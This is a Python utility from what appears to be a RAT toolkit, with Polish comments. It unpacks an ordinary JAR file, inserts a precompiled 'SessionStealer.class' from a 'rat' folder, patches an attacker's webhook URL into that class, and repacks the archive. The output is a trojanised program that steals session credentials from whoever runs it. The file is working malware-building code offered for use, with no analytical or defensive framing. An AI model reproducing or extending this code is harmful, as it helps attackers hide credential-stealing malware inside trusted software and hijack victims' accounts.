# utils/jar_wrapper.py
# language: python, file: jar_wrapper.py, runtime: Python 3, target: no-javac JAR wrapper
import zipfile
import tempfile
import shutil
import os
from pathlib import Path

PLACEHOLDER = "%%WEBHOOK%%"  # musi być dokładnie tej długości w skompilowanym classie

def patch_class(class_bytes: bytes, webhook: str) -> bytes:
    ph = PLACEHOLDER.encode("utf-8")
    if ph not in class_bytes:
        raise Exception("Placeholder nie znaleziony w classie — skompiluj SessionStealer z dokładnie %%WEBHOOK%%")
    wh = webhook.encode("utf-8")
    if len(wh) > len(ph):
        raise Exception(f"Webhook za długi (max {len(ph)} znaków)")
    padded = wh.ljust(len(ph), b"\x00")[:len(ph)]
    return class_bytes.replace(ph, padded, 1)

def wrap_jar(original_jar: Path, webhook: str, output_jar: Path):
    base = Path(__file__).parent.parent
    stealer_src = base / "rat" / "SessionStealer.class"  # prekompilowany plik z placeholderem
    if not stealer_src.exists():
        raise Exception("Brak SessionStealer.class w rat/ — wrzuć skompilowany z %%WEBHOOK%%")

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        extract_dir = tmp_path / "extracted"
        extract_dir.mkdir()

        with zipfile.ZipFile(original_jar, "r") as zf:
            zf.extractall(extract_dir)

        class_data = stealer_src.read_bytes()
        patched = patch_class(class_data, webhook)
        (extract_dir / "SessionStealer.class").write_bytes(patched)

        with zipfile.ZipFile(output_jar, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(extract_dir):
                for file in files:
                    full = Path(root) / file
                    arc = full.relative_to(extract_dir)
                    zf.write(full, arc)

    print("OK")
